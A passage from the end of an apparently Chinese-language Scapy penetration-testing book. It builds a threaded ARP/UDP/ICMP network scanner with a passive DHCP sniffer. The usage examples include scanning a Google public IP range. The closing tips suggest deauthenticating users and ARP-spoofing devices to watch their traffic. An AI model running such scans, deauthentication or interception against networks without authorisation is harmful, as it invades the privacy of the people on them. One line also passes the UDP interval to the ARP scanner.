            self.threads.append(thread)
            thread.start()
        # create a thread for the UDP scanner
        if self.udpscanner_interval:
            thread = UDPScanner(self.subnets, self.timeout, self.udpscanner_interval)
            self.threads.append(thread)
            thread.start()
        # create a thread for the ICMP scanner
        if self.icmpscanner_interval:
            thread = ICMPScanner(self.subnets, self.timeout, self.icmpscanner_interval)
            self.threads.append(thread)
            thread.start()
        while True:
            # loop through the threads
            for thread in self.threads:
                # add the connected devices to the dataframe
                with thread.lock:
                    connected_devices = pd.concat([connected_devices, pd.DataFrame(thread.connected_devices)])
                # get the MAC addresses when the MAC is None
                try:
                    connected_devices["mac"] = connected_devices.apply(lambda x: get_mac(x["ip"]) if x["mac"] is None else x["mac"], axis=1)
                except ValueError:
                    pass  # most likely the dataframe is empty
                # set the connected devices
                with self.lock:
                    self.connected_devices = pd.concat([self.connected_devices, connected_devices])
                time.sleep(self.interval)
```

这个类接受扫描器的 `interval`（间隔）秒数。如果间隔为 0，则该扫描器将根本不会运行。

在 `run()` 方法中，我们调用扫描器并将连接的设备合并在一起；我们甚至使用 `get_mac()` 函数来获取 MAC 地址，以防某个 IP 地址没有对应的 MAC 地址（在 ICMP 和 UDP 扫描器中就是这种情况）。

当然，你会说许多 IP 地址会重复，因为所有扫描器都是独立运行的，而且到目前为止还没有通信方式。

这个高级网络扫描器的强大之处在于，如果一个扫描器没有检测到设备，另一个扫描器会检测到。因此，为了能够合并 IP 地址，下面的函数负责这项工作：

## aggregate_connected_devices 函数

```python
# a function to aggregate the connected devices from the NetworkScanner class and the PassiveSniffer
def aggregate_connected_devices(previous_connected_devices, network_scanner, passive_sniffer):
    # get the connected devices from the network scanner
    with network_scanner.lock:
        connected_devices = network_scanner.connected_devices
    # get the connected devices from the passive sniffer
    if passive_sniffer:
        with passive_sniffer.lock:
            passive_devices = passive_sniffer.connected_devices
    else:
        # create an empty list
        passive_devices = []
    # combine the connected devices from the previous scan, the network scanner, and the passive sniffer
    connected_devices = pd.concat([
        previous_connected_devices,
        connected_devices,
        pd.DataFrame(passive_devices, columns=["ip", "mac", "hostname", "vendor_id"])  # convert the list to a dataframe
    ])
    # remove duplicate ip addresses with least info
    connected_devices = connected_devices.sort_values(["mac", "hostname", "vendor_id"], ascending=False).drop_duplicates("ip", keep="first")
    # connected_devices.drop_duplicates(subset="ip", inplace=True)
    # drop the rows with None IP Addresses
    connected_devices.dropna(subset=["ip"], inplace=True)
    # sort the connected devices by ip & reset the index
    connected_devices = connected_devices.sort_values(by="ip")
    connected_devices = connected_devices.reset_index(drop=True)
    return connected_devices
```

聚合函数接收先前连接的设备、`NetworkScanner()` 和 `PassiveSniffer()` 实例，并将所有连接的设备合并成一个准备就绪的数据框。

合并后，我们删除信息最少的重复 IP 地址（一些 IP 地址通过我们的 DHCP 监听器带有 MAC、主机名和供应商 ID，因此我们需要保留这些信息），并在返回之前对它们进行排序。

### 编写主代码

最后，是 `main()` 函数：

```python
def main(args):
    if not args.network:
        # 获取网关、子网和子网掩码
        _, subnet, netmask = get_gateway_subnet_netmask(conf.iface)
        # 获取 CIDR
        cidr = netmask_to_cidr(netmask)
        subnets = [f"{subnet}/{cidr}"]
    else:
        # 检查传入的网络是否为有效的 <subnet>/<cidr> 格式
        if is_valid_subnet_cidr(args.network):
            subnets = [args.network]
        elif is_valid_ip_range(args.network):
            # 将 IP 范围转换为子网
            subnets = ip_range_to_subnets(args.network)
            print(f"[+] 已将 {args.network} 转换为 {subnets}")
        else:
            print(f"[-] 无效的网络: {args.network}")
            # 获取网关、子网和子网掩码
            _, subnet, netmask = get_gateway_subnet_netmask(conf.iface)
            # 获取 CIDR
            cidr = netmask_to_cidr(netmask)
            subnets = [f"{subnet}/{cidr}"]
            print(f"[*] 使用默认网络: {subnets}")
    # 如果指定了，则启动被动嗅探器
    if args.passive:
        passive_sniffer = PassiveSniffer(subnets)
        passive_sniffer.start()
    else:
        passive_sniffer = None
    connected_devices = pd.DataFrame(columns=["ip", "mac"])
    # 创建网络扫描器对象
    network_scanner = NetworkScanner(subnets, timeout=args.timeout,
                                     arpscanner_interval=args.udp,
                                     udpscanner_interval=args.udp,
                                     icmpscanner_interval=args.icmp, interval=args.interval)
    network_scanner.start()
    # 休眠 5 秒，给用户时间阅读一些日志消息
    time.sleep(5)
    try:
        while True:
            # 聚合已连接的设备
            connected_devices = aggregate_connected_devices(connected_devices, network_scanner, passive_sniffer)
            # 创建已连接设备的副本数据框
            printing_devices_df = connected_devices.copy()
            # 在开头添加从 1 到 n 的索引列
            printing_devices_df.insert(0, "index", range(1, len(printing_devices_df) + 1))
            # 重命名列
            printing_devices_df.columns = ["设备", "IP 地址", "MAC 地址", "主机名", "DHCP 供应商 ID"]
            # 清屏
            os.system("cls" if os.name == "nt" else "clear")
            # 打印数据框
            if not printing_devices_df.empty:
                with print_lock:
                    print(printing_devices_df.to_string(index=False))
            # 休眠几秒
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("[+] 正在停止网络扫描器")
        # 如果被动嗅探器正在运行，则停止它
        if passive_sniffer:
            passive_sniffer.join()
```

首先，`main()` 函数会检查是否向脚本传递了网络参数。如果是，我们会检查传递的网络文本是否为有效的子网地址。如果有效，我们创建一个包含一个子网的列表。如果无效，我们检查它是否是一个 IP 范围，并将其转换为子网。

如果未指定网络或指定的格式错误，我们将使用 `get_gateway_subnet_netmask()` 工具函数自动检测默认接口的网络。

其次，如果传递了 `passive` 参数，我们将启动被动嗅探器。

第三，我们启动网络扫描器并将间隔时间传递给它。之后，我们启动主程序循环，该循环不断从扫描器中提取已连接的设备，使用 `aggregate_connected_devices()` 函数进行聚合，最后打印它们。

如果检测到 CTRL+C，我们将通过 `KeyboardInterrupt` 捕获它，并在被动嗅探器运行时停止它。

对于最终代码，让我们使用 `argparse` 模块来解析命令行参数并将其传递给 `main()` 函数：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="高级网络扫描器")
    parser.add_argument("-n", "--network", help="要扫描的网络，格式为 <subnet>/<cidr>，例如 192.168.1.0/24。"
                        "或者是一个 IP 地址范围，例如 192.168.1.1-192.168.1.255。"
                        "如果未指定，将自动检测默认接口的网络")
    parser.add_argument("-t", "--timeout", help="每次扫描的超时时间，默认为 3 秒", type=float, default=3.0)
    parser.add_argument("-a", "--arp", help="ARP 扫描器间隔（秒），默认为 60 秒", type=int,
                        default=60)
    parser.add_argument("-u", "--udp", help="UDP 扫描器间隔（秒），默认为 60 秒", type=int,
                        default=60)
    parser.add_argument("-p", "--icmp", help="ICMP 扫描器间隔（秒），默认为 60 秒", type=int,
                        default=60)
    parser.add_argument("-i", "--interval", help="打印已连接设备的间隔（秒），默认为 5"
                        " 秒", type=int, default=5)
    parser.add_argument("--passive", help="使用被动嗅探", action="store_true")
    # 解析参数
    args = parser.parse_args()
    # 运行程序
    main(args)
```

好的，总共需要传递七个参数：

- `-n` 或 `--network`：要扫描的网络，格式为子网或 IP 范围。如前所述，如果未指定，将自动检测网络。
- `-t` 或 `--timeout`：每次扫描的超时时间（秒）；默认为 3。
- `-a` 或 `--arp`：ARP 扫描器间隔，默认为 60 秒，意味着 ARP 扫描器将每 60 秒运行一次。如果设置为 0，则禁用 ARP 扫描器。
- `-u` 或 `--udp`：与 ARP 扫描器行为相同，但用于 UDP 扫描器。
- `-p` 或 `--icmp`：与上述相同，但用于 ICMP 扫描器。
- `-i` 或 `--interval`：打印已连接设备的间隔（秒）；默认为 5。
- `--passive`：是否运行被动监控（即 `PassiveSniffer()` 类）。

### 运行程序

太棒了！我们终于完成了！现在让我们运行我们的程序。

所有扫描器都会自动运行，无需指定它们。不传递任何参数启动脚本：

程序将运行并无限期地持续扫描活动的 IP 地址，直到你通过 CTRL+C 退出。
默认情况下，ARP、ICMP 和 UDP 扫描器是启用的，并且每 60 秒运行一次；你可以更改每个扫描器的间隔：

```bash
$ python advanced_network_scanner.py -a 30 -u 120 -p 120
```

下面的执行将每 30 秒运行一次 ARP 扫描器，每两分钟运行一次 UDP 和 ICMP 扫描器。

某些设备可能离扫描器太远，导致发送数据包回传时出现延迟。因此，`timeout` 参数允许你调整这一点。你可以增加它以等待更长时间，或减少它以等待更短时间。默认情况下，`timeout` 参数为 3 秒；让我们将其更改为 1 以进行更快的扫描：

```bash
$ python advanced_network_scanner.py -t 1
```

你也可以使用该程序扫描你选择的私有网络。如果你的设备连接到多个网络（通过多个网卡），你可以：

```bash
$ python advanced_network_scanner.py -n 192.168.43.0/24
```

这将扫描 192.168.43.0/24 子网。你也可以用它来扫描互联网上的一个 IP 范围（扫描 Google 的一个 IP 范围）：

```bash
$ python advanced_network_scanner.py -n 216.58.192.0-216.58.223.255 -a 300 -p 300 -u 300
```

由于 IP 范围有点大，我将扫描器间隔增加到了 5 分钟。运行它，几分钟后，你将获得该范围内活动 IP 地址的列表。
回到本地网络扫描。被动嗅探器是该脚本的一大优势；让我们添加它：

```bash
$ python advanced_network_scanner.py --passive
```

现在，使用 ARP、UDP、ICMP 扫描器和被动嗅探器检测设备要快得多。运行几分钟后，这是我的输出：

| 设备 | IP 地址 | MAC 地址 | 主机名 | DHCP 供应商 ID |
|---|---|---|---|---|
| 1 | 192.168.1.1 | 68:7b:b7:be | None | None |
| 2 | 192.168.1.100 | ca:0a:7e:7d | Abdou-s-A52s | android-dhcp-12 |
| 3 | 192.168.1.101 | b2:9a:04:f4 | None | None |
| 4 | 192.168.1.105 | d8:65:55:49 | DESKTOP-PSU2DCJ | MSFT 5.0 |
| 5 | 192.168.1.107 | c2:47:06:a8 | None | None |
| 6 | 192.168.1.109 | ea:ad:be:ff | DESKTOP-JCAH48A | MSFT 5.0 |
| 7 | 192.168.1.117 | 64:02:07:50 | None | None |
| 8 | 192.168.1.132 | ea:8b:83:e3 | None | None |
| 9 | 192.168.1.166 | 48:7e:b1:4a | None | None |

这太棒了；你可以看到我们的网络扫描器现在更加健壮，所有设备都被检测到了（我已在路由器仪表板中确认）；有些设备不回复 ICMP，UDP 会检测到它们，有些设备不发送 ARP 回复，ICMP 或 UDP 扫描器会检测到它们。
DHCP 监听器也按预期工作；程序检测到了三台设备的主机名，因为这三台设备是在我们运行脚本后连接到网络的。
我们还仅通过 DHCP 请求数据包得知，192.168.1.105 和 192.168.1.109 设备是 Windows 机器，因为它们使用 MSFT 5.0 作为其 DHCP 类供应商标识符。我们还知道 192.168.1.100（我的手机）是一部 Android 12 版本的手机。

## 最后的话与扩展程序的提示

好了！我们的程序就到这里了。剩下的段落是一些提示，供你进一步扩展程序并为其添加更多功能。
我请求你做的第一个代码更改是添加向程序传递接口名称的能力。目前，该程序只使用默认网卡。但是，如果你有多个网络接口，你可能需要在每次操作中指定接口名称。

添加这个功能并不困难，因为数据包发送函数（例如 `srp()` 和 `sr1()` 函数）以及 `sniff()` 函数已经具备了 `iface` 属性；你只需在我们创建的类中添加传递即可。

请注意，我们没有在扫描器或被动监控中打印任何消息；你可以取消注释这些打印语句来查看程序的工作原理。然而，为了在大型程序中实现更可靠的日志记录，建议使用 `logging` 模块（我们已经导入了它）将消息记录到日志文件中，而不是打印到控制台。

你还需要为文件日志记录创建一个单独的锁，因为多个线程可能同时读写，这可能导致数据丢失和文本重叠。

既然你知道 DHCP 请求数据包可以提供大量有用信息，你可以使用我们在前面章节中创建的取消认证脚本来取消网络用户的认证，这样他们就会再次发起 DHCP 请求。因此，你将能够获取主机名和 DHCP 厂商 ID。

另一个功能是添加 MAC 厂商查询。我相信有许多 API 可以免费将 MAC 地址转换为 MAC 厂商名称；这将为每个设备及其网卡的制造商添加更多信息。

在 ICMP 扫描器中，我们依赖 ICMP 回复来判断设备是否在线。如果你长时间运行程序，一些设备可能已经断开连接，但仍然在你的列表中。

因此，添加一个新列来显示 ICMP 回复的延迟（就像 `ping` 命令一样）是个好主意。如果延迟不再显示，这表明设备可能已断开连接，你可以将其从列表中省略。

另一个小功能是你可以使用 `colorama` 模块为设备类型着色。例如，你可以将网关（即接入点）与其他设备以及你的个人设备用不同的颜色区分开来（以便区分）。

一个重大且令人兴奋的功能是，你可以对检测到的设备执行 ARP 欺骗，从而能够监控所有经过互联网的流量。

在这种情况下，你可以看到许多有用的信息，例如正在访问的网站、DNS 请求、上传或下载的数据量等等。

## 总结

在本书即将结束之际，回顾我们使用 Scapy 和 Python 进行网络渗透测试所探索的各种技术和工具非常重要。我们首先打下了坚实的基础，向你介绍了 Scapy 以及如何在不同平台上安装它。然后，我们在此基础上构建了一个简单的网络扫描器和 DHCP 监听器，这些是理解和分析网络流量的基本工具。

我们进一步深入无线网络世界，利用网卡的监听模式功能。这使我们能够执行各种基于 Wi-Fi 的攻击，例如强制用户断开网络连接、创建欺骗性的伪造接入点，以及构建一个多功能的 Wi-Fi 扫描器。我们还处理了最常见的拒绝服务攻击之一——SYN 洪泛攻击，演示了如何伪造和发送恶意数据包来淹没目标系统。

我们将重点转向网络数据包的操纵，探索了 ARP 欺骗和 DNS 欺骗等技术，这两种技术都可用于拦截和操纵网络流量。然后，我们研究了如何嗅探 HTTP 数据包，揭示客户端和服务器之间传输的信息，甚至更进一步，演示了如何将代码注入 HTTP 响应以操纵网页内容。

我们利用 `threading` 模块来加速扫描过程，并实现了被动监控，以检测可能不响应传统扫描技术的设备。

贯穿本书，我们的目标是为你提供有效分析、操纵和与网络交互的知识和工具。当你继续探索网络渗透测试和道德黑客的世界时，请记住，能力越大，责任越大。请将你在这里学到的技能用于正当用途，并且在处理实际网络时务必寻求许可。

我们希望这本书能激励你更深入地探索网络和数据包操纵这个迷人的世界。继续实验、学习，并突破 Python 和 Scapy 的可能性边界。旅程才刚刚开始，还有许多东西等待发现。祝你好运，黑客愉快！